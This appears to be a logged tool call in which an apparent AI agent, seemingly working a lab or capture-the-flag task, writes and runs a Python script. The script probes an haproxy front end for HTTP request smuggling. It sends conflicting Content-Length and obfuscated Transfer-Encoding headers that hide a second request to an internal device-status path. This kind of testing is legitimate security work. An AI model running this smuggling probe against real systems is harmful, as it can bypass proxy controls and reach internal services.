# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_reason":"直接对 haproxy 用有区分力的 CL/TE 对照测出每种 TE 值是否被识别为 chunked","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/probe8.py \u003c\u003c'PY'\nimport socket,time\nip='172.18.0.5'\ndef send(name,te_bytes,cl=6,wait=1.8):\n    body='0\\r\\n\\r\\nGET /devices/cpu_arm/status HTTP/1.1\\r\\nHost: internal.router\\r\\n\\r\\n'\n    req=('POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nContent-Length: %d\\r\\nTransfer-Encoding: '%cl).encode()+te_bytes+b'\\r\\nConnection: keep-alive\\r\\n\\r\\n'+body.encode()\n    s=socket.create_connection((ip,8001),timeout=5); s.settimeout(wait)\n    s.sendall(req)\n    out=b'';t0=time.time()\n    try:\n        while time.time()-t0\u003cwait+0.4:\n            b=s.recv(65535)\n            if not b: break\n            out+=b\n    except socket.timeout: pass\n    s.close()\n    t=out.decode('latin1')\n    codes=[l for l in t.split('\\r\\n') if l.startswith('HTTP/')]\n    print('%-26r codes=%s chunked_used=%s upstream=%s' % (te_bytes, codes, '200 OK' in t, 'X-Upstream-Proxy' in t))\n\nfor te in [b'chunked', b'xchunked', b'chunked;foo', b'chunked,identity', b'identity,\\x0bchunked', b'\\x0bchunked', b'chunked\\x0b', b'chunked!', b'chun ked', b'CHUNKED']:\n    send(te, te)\nPY\npython3 /tmp/probe8.py","timeout":90},"identifier":"haproxy_te_detection_matrix"}
```

